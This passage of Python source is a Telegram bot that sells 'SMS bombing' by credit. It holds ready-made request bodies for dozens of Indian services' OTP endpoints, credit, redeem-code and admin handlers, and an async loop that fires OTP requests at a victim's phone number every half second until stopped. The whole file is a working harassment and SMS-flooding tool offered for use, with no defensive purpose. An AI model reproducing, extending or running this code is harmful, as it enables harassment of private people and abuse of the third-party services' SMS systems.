        return f'{{"phone":"{phone}","country_code":"+91","app_signature":"wk+avHrHZf2"}}'
    elif api_name == "Orange Health OTP":
        return f'{{"mobile_number":"{phone}","customer_auto_fetch_message":true}}'
    elif api_name == "Jobhai OTP":
        return f'{{"phone":"{phone}"}}'
    elif api_name == "Mconnect OTP":
        return f'{{"mobile_number":"+91{phone}"}}'
    elif api_name == "AstroSage Varta OTP":
        return f"operation_name=signup&countrycode=91&phoneno={phone}&deviceid=&jsonpcall=1&fromresend=0"
    elif api_name == "Spinny OTP":
        return f'{{"contact_number":"{phone}","whatsapp":false,"code_len":4,"expected_action":"login"}}'
    elif api_name == "Dream11 OTP":
        return f'{{"channel":"sms","flow":"SIGNUP","phoneNumber":"{phone}","templateName":"default"}}'
    elif api_name == "CityMall OTP":
        return f'{{"phone_number":"{phone}"}}'
    elif api_name == "Bella Vita OTP":
        return f'{{"medium":"sms","phoneNumber":"%2B91{phone}","storeUrl":"bellavita1.myshopify.com"}}'
    elif api_name == "Oyo OTP":
        return f'{{"phone":"{phone}","country_code":"+91","nod":4}}'
    elif api_name == "Myma OTP":
        return f'{{"countrycode":"+91","mobile":"91{phone}","is_otpgenerated":false,"app_version":"-1"}}'
    elif api_name == "Freedo Rentals OTP":
        return f'{{"email_id":"test@example.com","first_name":"User","mobile_number":"{phone}"}}'
    elif api_name == "Licious OTP":
        return f'{{"phone":"{phone}","captcha_token":null}}'
    elif api_name == "Cosmofeed OTP":
        return f'{{"phoneNumber":"{phone}","countryCode":"+91","data":{{"email":"test@example.com"}},"authScreen":"signup-screen","userIsConvertingToCreator":false}}'
    elif api_name == "Bisleri OTP":
        return f'{{"email":"test@example.com","mobile":"{phone}"}}'
    elif api_name == "Evital OTP":
        return f'{{"pharmacy_name":"TestPharm","mobile":"{phone}","referral_code":"","email_id":"test@example.com","zip_code":"110086","device_id":"test123","app_version":"desktop","device_name":"Chrome"}}'
    elif api_name == "QuickRide OTP":
        return f"contactNo={phone}&countryCode=%2B91&appName=Quick%20Ride"
    elif api_name == "Clovia OTP":
        return ""  # GET request, no body
    elif api_name == "Kwikfix OTP":
        return f'{{"phone":"{phone}"}}'
    elif api_name == "Brevistay OTP":
        return f'{{"is_otp":1,"is_password":0,"mobile":"{phone}"}}'
    elif api_name == "Hourly Rooms OTP":
        return f'{{"phone":"{phone}"}}'
    elif api_name == "Madras Mandi OTP":
        return f'------WebKitFormBoundary\r\nContent-Disposition: form-data; name="phone"\r\n\r\n+91{phone}\r\n------WebKitFormBoundary\r\nContent-Disposition: form-data; name="scope"\r\n\r\nclient\r\n------WebKitFormBoundary--\r\n'
    elif api_name == "Bharat Loan OTP":
        return f"mobile={phone}&current_page=login&is_existing_customer=2"
    elif api_name == "Pagarbook OTP":
        return f'{{"phone":"{phone}","language":1}}'
    elif api_name == "Vahak OTP":
        return f'{{"phone_number":"{phone}","scope":0,"is_whatsapp":false}}'
    elif api_name == "Redcliffe Labs OTP":
        return f'{{"phone_number":"{phone}","short":true}}'
    elif api_name == "Ixigo OTP":
        return f"sixDigitOTP=true&resendOnCall=false&prefix=%2B91&resendOnWhatsapp=false&phone={phone}"
    elif api_name == "55Club OTP":
        return f'{{"phone":"91{phone}","codeType":1,"language":0}}'
    elif api_name == "Zerodha OTP":
        return f'{{"mobile":"{phone}","source":"zerodha","partner_id":""}}'
    elif api_name == "Testbook OTP":
        return f'{{"mobile":"{phone}","firstVisitSource":{{"type":"organic","utm_source":"google","utm_medium":"organic"}},"signupSource":{{"type":"organic","utm_source":"google","utm_medium":"organic"}},"signupDetails":{{"page":"HomePage","pagePath":"/","pageType":"HomePage"}}}}'
    elif api_name == "Medibuddy OTP":
        return f'{{"source":"medibuddyInWeb","platform":"medibuddy","phonenumber":"{phone}","flow":"Retail-Login-Home-Flow","idealLoginFlow":false}}'
    elif api_name == "TradeIndia Reg OTP":
        return f'------WebKitFormBoundary\r\nContent-Disposition: form-data; name="country_code"\r\n\r\n+91\r\n------WebKitFormBoundary\r\nContent-Disposition: form-data; name="phone"\r\n\r\n{phone}\r\n------WebKitFormBoundary\r\nContent-Disposition: form-data; name="whatsapp_update"\r\n\r\ntrue\r\n------WebKitFormBoundary\r\nContent-Disposition: form-data; name="name"\r\n\r\nTestUser\r\n------WebKitFormBoundary\r\nContent-Disposition: form-data; name="email"\r\n\r\ntest@example.com\r\n------WebKitFormBoundary\r\nContent-Disposition: form-data; name="terms"\r\n\r\ntrue\r\n------WebKitFormBoundary--\r\n'
    elif api_name == "Beyoung OTP":
        return f'{{"username":"{phone}","username_type":"mobile","service_type":0}}'
    elif api_name == "Wrogn OTP":
        return f'{{"username":"+91{phone}","type":"mobile","domain":"wrogn.com","recaptcha_token":""}}'
    elif api_name == "Medkart OTP":
        return f'{{"mobile_no":"{phone}"}}'
    elif api_name == "Coverfox OTP":
        return f"contact={phone}"
    elif api_name == "Wooden Street OTP":
        return f"telephone={phone}&firstname=Test&pincode=110086&email=test@example.com&password=Test@123&pagesource=onload&login=2&userput_otp="
    elif api_name == "GoMechanic OTP":
        return f'{{"number":"{phone}","source":"website","random_id":"K6z9b"}}'
    elif api_name == "Lovelocal OTP":
        return f'{{"phone_number":"{phone}","role":"CUSTOMER"}}'
    elif api_name == "Tyreplex OTP":
        return f"perform_action=sendOTP&mobile_no={phone}&action_type=order_login"
    elif api_name == "Udaan OTP":
        return f"mobile={phone}"
    elif api_name == "Xylem OTP":
        return f'{{"mobile":"{phone}","countryCode":"+91","firstName":"TestUser"}}'
    elif api_name == "NoBroker V1 OTP":
        return f"phone=%2B91{phone}"
    elif api_name == "Vidyakul OTP":
        return f"phone={phone}"
    elif api_name == "WoodenStreet Register":
        return f'{{"firstname":"Test","email":"test@example.com","telephone":"{phone}","password":"Test@123","isGuest":0,"pincode":"110001"}}'
    
    # Default fallback for any unmatched API
    return f'{{"mobile":"{phone}"}}'

# ================= FILE HANDLING (unchanged) =================
def load_data():
    if not os.path.exists(DATA_FILE):
        data = {"users": {}, "codes": {}, "banned": []}
        save_data(data)
        return data
    try:
        with open(DATA_FILE, "r") as f:
            return json.load(f)
    except:
        return {"users": {}, "codes": {}, "banned": []}

def save_data(data):
    with open(DATA_FILE, "w") as f:
        json.dump(data, f, indent=4)

def get_user(user_id):
    data = load_data()
    user_id = str(user_id)
    if user_id not in data["users"]:
        data["users"][user_id] = {
            "credits": 0,
            "last_daily": "",
            "total_attacks": 0,
            "username": "",
            "first_name": ""
        }
        save_data(data)
    return data["users"][user_id]

def update_credits(user_id, amount):
    data = load_data()
    user_id = str(user_id)
    if user_id not in data["users"]:
        data["users"][user_id] = {"credits": 0, "last_daily": "", "total_attacks": 0, "username": "", "first_name": ""}
    data["users"][user_id]["credits"] += amount
    save_data(data)
    return data["users"][user_id]["credits"]

# ================= UI MENUS (unchanged) =================
def main_menu():
    kb = telebot.types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        telebot.types.InlineKeyboardButton("⚔️ START BOMB", callback_data="start"),
        telebot.types.InlineKeyboardButton("⏹️ STOP BOMB", callback_data="stop")
    )
    kb.add(
        telebot.types.InlineKeyboardButton("💰 MY CREDITS", callback_data="credits"),
        telebot.types.InlineKeyboardButton("🎁 DAILY BONUS", callback_data="daily")
    )
    kb.add(
        telebot.types.InlineKeyboardButton("🎟️ REDEEM CODE", callback_data="redeem_menu"),
        telebot.types.InlineKeyboardButton("📊 MY STATS", callback_data="mystats")
    )
    kb.add(
        telebot.types.InlineKeyboardButton("❓ HELP", callback_data="help"),
        telebot.types.InlineKeyboardButton("👤 MY ID", callback_data="myid")
    )
    return kb

def admin_menu():
    kb = telebot.types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        telebot.types.InlineKeyboardButton("📊 STATS", callback_data="admin_stats"),
        telebot.types.InlineKeyboardButton("👥 USERS LIST", callback_data="users_list")
    )
    kb.add(
        telebot.types.InlineKeyboardButton("🎟️ GEN CODE", callback_data="gen_code"),
        telebot.types.InlineKeyboardButton("🚫 BAN USER", callback_data="ban_user")
    )
    kb.add(
        telebot.types.InlineKeyboardButton("✅ UNBAN USER", callback_data="unban_user"),
        telebot.types.InlineKeyboardButton("💰 ADD CREDITS", callback_data="add_credits")
    )
    kb.add(
        telebot.types.InlineKeyboardButton("♾️ UNLIMITED CREDITS", callback_data="unlimited_credits"),
        telebot.types.InlineKeyboardButton("🔍 FIND USER", callback_data="find_user")
    )
    kb.add(
        telebot.types.InlineKeyboardButton("📜 BANNED LIST", callback_data="banned_list"),
        telebot.types.InlineKeyboardButton("🔙 BACK TO MAIN", callback_data="back_to_main")
    )
    kb.add(
        telebot.types.InlineKeyboardButton("🔄 RESET ALL CREDITS", callback_data="reset_all_credits")
    )
    return kb

# ================= START COMMAND (unchanged) =================
@bot.message_handler(commands=['start'])
def start_command(m):
    user_id = m.chat.id
    data = load_data()
    if str(user_id) in data.get("banned", []):
        bot.send_message(user_id, "🚫 YOU ARE BANNED!")
        return
    user = get_user(user_id)
    data = load_data()
    data["users"][str(user_id)]["username"] = m.from_user.username or ""
    data["users"][str(user_id)]["first_name"] = m.from_user.first_name or ""
    save_data(data)
    welcome_text = f"""
🎯 **WELCOME TO SMS BOMBER BY BALRAJ SOHAL JI** 🎯

👤 **USER ID:** `{user_id}`
💰 **CREDITS:** `{user['credits']}`
⚔️ **1 BOMB = 10 CREDITS**
📊 **TOTAL ATTACKS:** `{user.get('total_attacks', 0)}`

📌 **HOW TO USE:**
1. Click START BOMB button
2. Send 10 digit phone number
3. Wait for bombing to complete

🎁 **DAILY BONUS:** 50 CREDITS

👑 **ADMIN:** Use /admin for admin panel
"""
    bot.send_message(user_id, welcome_text, parse_mode="Markdown", reply_markup=main_menu())

# ================= ADMIN COMMAND (unchanged) =================
@bot.message_handler(commands=['admin'])
def admin_panel(m):
    if m.chat.id not in ADMIN_IDS:
        bot.send_message(m.chat.id, "❌ You are not authorized to use this command!")
        return
    bot.send_message(m.chat.id, "👑 **ADMIN CONTROL PANEL** 👑\n\nSelect an option below:", parse_mode="Markdown", reply_markup=admin_menu())

# ================= RESET CREDITS COMMAND (unchanged) =================
@bot.message_handler(commands=['resetcredits'])
def reset_all_credits_cmd(m):
    if m.chat.id not in ADMIN_IDS:
        bot.send_message(m.chat.id, "❌ Admin only.")
        return
    data = load_data()
    for uid in data["users"]:
        data["users"][uid]["credits"] = 0
    save_data(data)
    for admin_id in ADMIN_IDS:
        bot.send_message(admin_id, "✅ All users' credits have been reset to 0.")

# ================= CALLBACK HANDLERS (unchanged) =================
@bot.callback_query_handler(func=lambda call: True)
def handle_callbacks(c):
    user_id = c.from_user.id
    data = load_data()
    if str(user_id) in data.get("banned", []):
        bot.answer_callback_query(c.id, "🚫 YOU ARE BANNED!", True)
        return

    # USER CALLBACKS
    if c.data == "start":
        bot.send_message(user_id, "📱 **SEND 10 DIGIT NUMBER:**\n\nExample: `9876543210`", parse_mode="Markdown")
        bot.register_next_step_handler(c.message, attack_start)
        bot.answer_callback_query(c.id)
    elif c.data == "stop":
        if user_id in bombing_status:
            bombing_status[user_id] = False
            bot.answer_callback_query(c.id, "⏹️ BOMBING STOPPED", True)
        else:
            bot.answer_callback_query(c.id, "❌ NO ACTIVE BOMBING", True)
    elif c.data == "credits":
        user = get_user(user_id)
        bot.answer_callback_query(c.id, f"💰 YOUR CREDITS: {user['credits']}\n⚔️ 1 BOMB = 10 CREDITS", True)
    elif c.data == "daily":
        user = get_user(user_id)
        today = datetime.now().strftime("%Y-%m-%d")
        if user.get("last_daily") == today:
            bot.answer_callback_query(c.id, "❌ ALREADY CLAIMED TODAY!", True)
            return
        update_credits(user_id, 50)
        data = load_data()
        data["users"][str(user_id)]["last_daily"] = today
        save_data(data)
        new_balance = get_user(user_id)["credits"]
        bot.answer_callback_query(c.id, f"🎁 +50 CREDITS!\n💰 NEW BALANCE: {new_balance}", True)
    elif c.data == "mystats":
        user = get_user(user_id)
        stats_text = f"""
📊 **YOUR STATS**

👤 **USER ID:** `{user_id}`
💰 **CREDITS:** `{user['credits']}`
⚔️ **TOTAL ATTACKS:** `{user.get('total_attacks', 0)}`
🎁 **LAST DAILY:** `{user.get('last_daily', 'Never')}`
        """
        bot.answer_callback_query(c.id)
        bot.send_message(user_id, stats_text, parse_mode="Markdown")
    elif c.data == "myid":
        bot.answer_callback_query(c.id, f"🆔 YOUR USER ID: {user_id}", True)
    elif c.data == "redeem_menu":
        bot.answer_callback_query(c.id)
        bot.send_message(user_id, "🎟️ **REDEEM CODE**\n\nSend code using:\n`/redeem YOUR_CODE`", parse_mode="Markdown")
    elif c.data == "help":
        help_text = """
❓ **HELP MENU** ❓

📌 **COMMANDS:**
/start - Start the bot
/redeem CODE - Redeem credit code

🖱️ **BUTTONS:**
⚔️ START BOMB - Start bombing a number
⏹️ STOP BOMB - Stop active bombing
💰 MY CREDITS - Check your balance
🎁 DAILY BONUS - Claim 50 free credits
📊 MY STATS - View your statistics
👤 MY ID - Show your user ID

💡 **TIPS:**
• Each bomb costs 10 credits
• Get daily bonus for free credits
• Redeem codes from admin
• Use STOP button to end bombing
        """
        bot.answer_callback_query(c.id)
        bot.send_message(user_id, help_text, parse_mode="Markdown")
    elif c.data == "back_to_main":
        bot.answer_callback_query(c.id)
        bot.send_message(user_id, "🏠 **MAIN MENU**", parse_mode="Markdown", reply_markup=main_menu())

    # ADMIN CALLBACKS (only if user is in ADMIN_IDS)
    elif user_id in ADMIN_IDS:
        if c.data == "admin_stats":
            data = load_data()
            total_users = len(data["users"])
            banned_count = len(data.get("banned", []))
            total_credits = sum(u.get("credits", 0) for u in data["users"].values())
            total_attacks = sum(u.get("total_attacks", 0) for u in data["users"].values())
            stats_text = f"""
📊 **BOT STATISTICS** 📊

👥 **TOTAL USERS:** `{total_users}`
🚫 **BANNED USERS:** `{banned_count}`
💰 **TOTAL CREDITS:** `{total_credits}`
⚔️ **TOTAL ATTACKS:** `{total_attacks}`
🎯 **ACTIVE APIS:** `{len(APIS)}`
            """
            bot.answer_callback_query(c.id)
            bot.send_message(user_id, stats_text, parse_mode="Markdown")
        elif c.data == "users_list":
            data = load_data()
            users = data["users"]
            if not users:
                bot.answer_callback_query(c.id, "No users found", True)
                return
            users_text = "👥 **USERS LIST**\n\n"
            for uid, uinfo in list(users.items())[:20]:
                users_text += f"🆔 `{uid}` - 💰 {uinfo.get('credits', 0)} credits - ⚔️ {uinfo.get('total_attacks', 0)} attacks\n"
            if len(users) > 20:
                users_text += f"\n... and {len(users) - 20} more users"
            bot.answer_callback_query(c.id)
            bot.send_message(user_id, users_text, parse_mode="Markdown")
        elif c.data == "gen_code":
            bot.answer_callback_query(c.id)
            bot.send_message(user_id, "🎟️ **GENERATE CODE**\n\nSend amount using:\n`/gen AMOUNT`\nMax: 1000 credits", parse_mode="Markdown")
        elif c.data == "ban_user":
            bot.answer_callback_query(c.id)
            bot.send_message(user_id, "🚫 **BAN USER**\n\nSend user ID using:\n`/ban USER_ID`", parse_mode="Markdown")
        elif c.data == "unban_user":
            bot.answer_callback_query(c.id)
            bot.send_message(user_id, "✅ **UNBAN USER**\n\nSend user ID using:\n`/unban USER_ID`", parse_mode="Markdown")
        elif c.data == "add_credits":
            bot.answer_callback_query(c.id)
            bot.send_message(user_id, "💰 **ADD CREDITS**\n\nSend using:\n`/addcredits USER_ID AMOUNT`", parse_mode="Markdown")
        elif c.data == "unlimited_credits":
            update_credits(user_id, 999999)
            bot.answer_callback_query(c.id, "♾️ UNLIMITED CREDITS ADDED! (999,999)", True)
        elif c.data == "find_user":
            bot.answer_callback_query(c.id)
            bot.send_message(user_id, "🔍 **FIND USER**\n\nSend user ID to find:\n`/find USER_ID`", parse_mode="Markdown")
        elif c.data == "banned_list":
            data = load_data()
            banned = data.get("banned", [])
            if not banned:
                bot.answer_callback_query(c.id, "No banned users", True)
                return
            banned_text = "🚫 **BANNED USERS**\n\n"
            for uid in banned:
                banned_text += f"🆔 `{uid}`\n"
            bot.answer_callback_query(c.id)
            bot.send_message(user_id, banned_text, parse_mode="Markdown")
        elif c.data == "reset_all_credits":
            data = load_data()
            for uid in data["users"]:
                data["users"][uid]["credits"] = 0
            save_data(data)
            bot.answer_callback_query(c.id, "✅ All users' credits have been reset to 0.", True)

# ========== FIND USER COMMAND (unchanged) ==========
@bot.message_handler(commands=['find'])
def find_user(m):
    if m.chat.id not in ADMIN_IDS:
        return
    args = m.text.split()
    if len(args) != 2:
        bot.send_message(m.chat.id, "Usage: /find USER_ID")
        return
    target_id = args[1]
    data = load_data()
    if target_id not in data["users"]:
        bot.send_message(m.chat.id, f"❌ User {target_id} not found!")
        return
    user = data["users"][target_id]
    user_info = f"""
👤 **USER FOUND**

🆔 **ID:** `{target_id}`
💰 **Credits:** `{user.get('credits', 0)}`
⚔️ **Attacks:** `{user.get('total_attacks', 0)}`
🎁 **Last Daily:** `{user.get('last_daily', 'Never')}`
📝 **Username:** @{user.get('username', 'N/A')}
👤 **Name:** {user.get('first_name', 'N/A')}
    """
    bot.send_message(m.chat.id, user_info, parse_mode="Markdown")

# ========== REDEEM COMMAND (unchanged) ==========
@bot.message_handler(commands=['redeem'])
def redeem_code(m):
    user_id = m.chat.id
    data = load_data()
    if str(user_id) in data.get("banned", []):
        bot.send_message(user_id, "🚫 BANNED")
        return
    args = m.text.split()
    if len(args) != 2:
        bot.send_message(user_id, "❌ Usage: `/redeem CODE`", parse_mode="Markdown")
        return
    code = args[1].upper()
    if "codes" not in data or code not in data["codes"]:
        bot.send_message(user_id, "❌ INVALID CODE!", parse_mode="Markdown")
        return
    amount = data["codes"].pop(code)
    save_data(data)
    new_balance = update_credits(user_id, amount)
    bot.send_message(user_id, f"✅ +{amount} CREDITS!\n💰 NEW BALANCE: {new_balance}", parse_mode="Markdown")

# ========== ADMIN COMMANDS (unchanged) ==========
@bot.message_handler(commands=['gen'])
def generate_code(m):
    if m.chat.id not in ADMIN_IDS:
        return
    args = m.text.split()
    if len(args) != 2:
        bot.send_message(m.chat.id, "Usage: /gen <amount> (max 1000)")
        return
    try:
        amount = int(args[1])
    except:
        bot.send_message(m.chat.id, "Invalid amount")
        return
    if amount > 1000:
        bot.send_message(m.chat.id, "Max 1000 credits")
        return
    code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=10))
    data = load_data()
    if "codes" not in data:
        data["codes"] = {}
    data["codes"][code] = amount
    save_data(data)
    bot.send_message(m.chat.id, f"✅ CODE: `{code}`\n💰 AMOUNT: {amount}", parse_mode="Markdown")

@bot.message_handler(commands=['ban'])
def ban_user(m):
    if m.chat.id not in ADMIN_IDS:
        return
    args = m.text.split()
    if len(args) != 2:
        bot.send_message(m.chat.id, "Usage: /ban USER_ID")
        return
    target_id = args[1]
    data = load_data()
    if "banned" not in data:
        data["banned"] = []
    if target_id not in data["banned"]:
        data["banned"].append(target_id)
        save_data(data)
    bot.send_message(m.chat.id, f"✅ BANNED: {target_id}")

@bot.message_handler(commands=['unban'])
def unban_user(m):
    if m.chat.id not in ADMIN_IDS:
        return
    args = m.text.split()
    if len(args) != 2:
        bot.send_message(m.chat.id, "Usage: /unban USER_ID")
        return
    target_id = args[1]
    data = load_data()
    if "banned" in data and target_id in data["banned"]:
        data["banned"].remove(target_id)
        save_data(data)
    bot.send_message(m.chat.id, f"✅ UNBANNED: {target_id}")

@bot.message_handler(commands=['stats'])
def stats_admin(m):
    if m.chat.id not in ADMIN_IDS:
        return
    data = load_data()
    total_users = len(data["users"])
    banned_count = len(data.get("banned", []))
    total_credits = sum(u.get("credits", 0) for u in data["users"].values())
    total_attacks = sum(u.get("total_attacks", 0) for u in data["users"].values())
    bot.send_message(
        m.chat.id,
        f"📊 STATS\n\n"
        f"USERS: {total_users}\n"
        f"BANNED: {banned_count}\n"
        f"CREDITS: {total_credits}\n"
        f"ATTACKS: {total_attacks}"
    )

@bot.message_handler(commands=['addcredits'])
def add_credits_admin(m):
    if m.chat.id not in ADMIN_IDS:
        return
    args = m.text.split()
    if len(args) != 3:
        bot.send_message(m.chat.id, "Usage: /addcredits <user_id> <amount>")
        return
    target_id = args[1]
    try:
        amount = int(args[2])
    except:
        bot.send_message(m.chat.id, "Invalid amount")
        return
    new_balance = update_credits(target_id, amount)
    bot.send_message(m.chat.id, f"✅ Added {amount} credits to {target_id}\nNew balance: {new_balance}")

@bot.message_handler(commands=['unlimited'])
def unlimited_credits(m):
    if m.chat.id not in ADMIN_IDS:
        return
    update_credits(m.chat.id, 999999)
    bot.send_message(m.chat.id, "♾️ UNLIMITED CREDITS ADDED! (999,999)")

# ========== BOMBING FUNCTIONS (unchanged) ==========
async def send_request(session, api, phone):
    try:
        api_name = api["name"]
        data_payload = make_data(phone, api_name)
        if api["method"] == "POST":
            async with session.post(api["url"], headers=api["headers"], data=data_payload, timeout=3) as r:
                return r.status
        else:
            async with session.get(api["url"], headers=api["headers"], timeout=3) as r:
                return r.status
    except:
        return None

async def run_bomber(chat_id, phone):
    bombing_status[chat_id] = True
    user = get_user(chat_id)
    if user["credits"] < 10 and chat_id not in ADMIN_IDS:
        bot.send_message(chat_id, "❌ NEED 10 CREDITS!\nGet daily bonus: /start", parse_mode="Markdown")
        return
    elif chat_id not in ADMIN_IDS:
        update_credits(chat_id, -10)
    data = load_data()
    data["users"][str(chat_id)]["total_attacks"] = data["users"][str(chat_id)].get("total_attacks", 0) + 1
    save_data(data)
    msg = bot.send_message(chat_id, f"⚔️ **BOMBING STARTED** ⚔️\n\n📱 TARGET: `{phone}`\n💳 CREDITS USED: 10\n📡 STATUS: ACTIVE", parse_mode="Markdown")
    sent = 0
    formats = [phone, "91" + phone, "+91" + phone]
    async with aiohttp.ClientSession() as session:
        while bombing_status.get(chat_id, True):
            api = random.choice(APIS)
            target = random.choice(formats)
            try:
                await send_request(session, api, target)
                sent += 1
                if sent % 30 == 0:
                    try:
                        remaining = get_user(chat_id)["credits"]
                        bot.edit_message_text(
                            f"⚔️ **BOMBING** ⚔️\n\n"
                            f"📱 TARGET: `{phone}`\n"
                            f"📨 SENT: `{sent}`\n"
                            f"💰 CREDITS LEFT: `{remaining}`\n\n"
                            f"⏹️ PRESS STOP TO END",
                            chat_id,
                            msg.message_id,
                            parse_mode="Markdown"
                        )
                    except:
                        pass
                await asyncio.sleep(0.5)
            except:
                pass
    try:
        bot.edit_message_text(
            f"✅ **BOMBING FINISHED** ✅\n\n"
            f"📱 TARGET: `{phone}`\n"
            f"📨 TOTAL SENT: `{sent}`\n"
            f"💳 CREDITS USED: 10\n\n"
            f"🔄 PRESS START AGAIN",
            chat_id,
            msg.message_id,
            parse_mode="Markdown"
        )
    except:
        pass

def attack_start(m):
    phone = m.text.strip()
    if not phone.isdigit() or len(phone) != 10:
        bot.send_message(m.chat.id, "❌ INVALID! Need 10 digits only\nExample: `9876543210`", parse_mode="Markdown")
        return
    if m.chat.id not in ADMIN_IDS and get_user(m.chat.id)["credits"] < 10:
        bot.send_message(m.chat.id, "❌ INSUFFICIENT CREDITS!\nGet daily bonus from /start", parse_mode="Markdown")
        return
    def run_async():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(run_bomber(m.chat.id, phone))
        loop.close()
    threading.Thread(target=run_async, daemon=True).start()
    bot.send_message(m.chat.id, f"🎯 **BOMBING INITIATED**\n\n📱 TARGET: `{phone}`\n💳 CREDITS DEDUCTED: 10", parse_mode="Markdown")

# ========== RUN BOT ==========
if __name__ == "__main__":
    print("=" * 40)
    print("🔥 ghop ghop ghop🔥")
    print("=" * 40)
    print(f"👑 ADMIN IDs: {ADMIN_IDS}")
    print(f"📁 DATA: {DATA_FILE}")
    print(f"🎯 APIS: {len(APIS)}")
    print("=" * 40)
    print("✅ BOT RUNNING...")
    print("=" * 40)
    bot.remove_webhook()
    while True:
        try:
            bot.infinity_polling(timeout=60, long_polling_timeout=60)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(5)